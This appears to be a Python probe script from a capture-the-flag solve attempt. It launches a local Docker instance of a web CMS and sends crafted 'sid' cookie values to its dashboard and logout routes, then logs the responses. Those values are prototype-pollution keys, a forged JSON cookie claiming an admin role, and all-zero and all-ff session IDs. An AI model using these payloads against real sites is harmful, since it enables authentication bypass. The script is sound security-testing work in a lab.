#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import http.client
import json
import os
import shutil
import socket
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "logout_cookie_value_side_effect_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-logout-cookie-value"
PORT = 18131
HOOK_LOG = OUT / "pp_hook.log"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(root: Path):
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def copy_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(seed / rel, RUNTIME / rel)
    chmod_tree(OUT)


def start_web():
    run(["docker", "rm", "-f", NAME])
    subprocess.run(["python3", str(ATTEMPT / "patch_web_pp.py")], cwd=CHAL, check=True)
    sh = """
set -euo pipefail
gosu whcms /work/solve/attempt-codex-08/whcms-web-pp-hooked > /work/solve/attempt-codex-08/logout_cookie_value_side_effect_probe/web.stdout 2> /work/solve/attempt-codex-08/logout_cookie_value_side_effect_probe/web.stderr &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{PORT}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "-e",
        f"WHCMS_PP_HOOK_LOG=/work/solve/attempt-codex-08/logout_cookie_value_side_effect_probe/pp_hook.log",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(100):
        try:
            with socket.create_connection(("127.0.0.1", PORT), timeout=0.3) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        if proc.poll() is not None:
            break
        time.sleep(0.2)
    raise RuntimeError("web did not become ready")


def request(path: str, cookie: str = ""):
    headers = {}
    if cookie:
        headers["Cookie"] = cookie
    conn = http.client.HTTPConnection("127.0.0.1", PORT, timeout=5)
    conn.request("GET", path, headers=headers)
    resp = conn.getresponse()
    body = resp.read(500).decode("utf-8", "replace")
    out = {
        "path": path,
        "cookie": cookie,
        "status": resp.status,
        "headers": dict(resp.getheaders()),
        "body_prefix": body,
    }
    conn.close()
    return out


def main():
    copy_runtime()
    proc = None
    cases = []
    try:
        proc = start_web()
        values = [
            "__proto__",
            "constructor",
            "prototype",
            "toString",
            "hasOwnProperty",
            "valueOf",
            "admin",
            "whale",
            "000000000000000000000000000000000000000000000000",
            "ffffffffffffffffffffffffffffffffffffffffffffffff",
            "j:{\"username\":\"whale\",\"role\":\"admin\"}",
            "s:__proto__.bogus",
        ]
        cases.append({"label": "baseline_dashboard", "response": request("/dashboard")})
        for value in values:
            cookie = f"sid={value}"
            before = request("/dashboard", cookie)
            logout = request("/logout", cookie)
            after_fresh = request("/dashboard")
            after_same = request("/dashboard", cookie)
            cases.append(
                {
                    "label": value,
                    "before": before,
                    "logout": logout,
                    "after_fresh": after_fresh,
                    "after_same": after_same,
                }
            )
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
    hook = HOOK_LOG.read_text(errors="replace") if HOOK_LOG.exists() else ""
    interesting = []
    for c in cases:
        statuses = [v.get("status") for k, v in c.items() if isinstance(v, dict)]
        if any(s not in (302, 303) for s in statuses):
            interesting.append(c["label"])
    proto_lines = [
        line for line in hook.splitlines()
        if "proto" in line and any(x in line for x in ["role", "username", "authenticated", "isAdmin"])
    ][-80:]
    summary = {
        "case_count": len(cases),
        "interesting": interesting,
        "set_cookie_samples": {
            c["label"]: c.get("logout", {}).get("headers", {}).get("Set-Cookie")
            for c in cases if "logout" in c
        },
        "proto_log_tail": proto_lines,
    }
    (OUT / "report.json").write_text(json.dumps({"summary": summary, "cases": cases, "hook_tail": hook[-20000:]}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
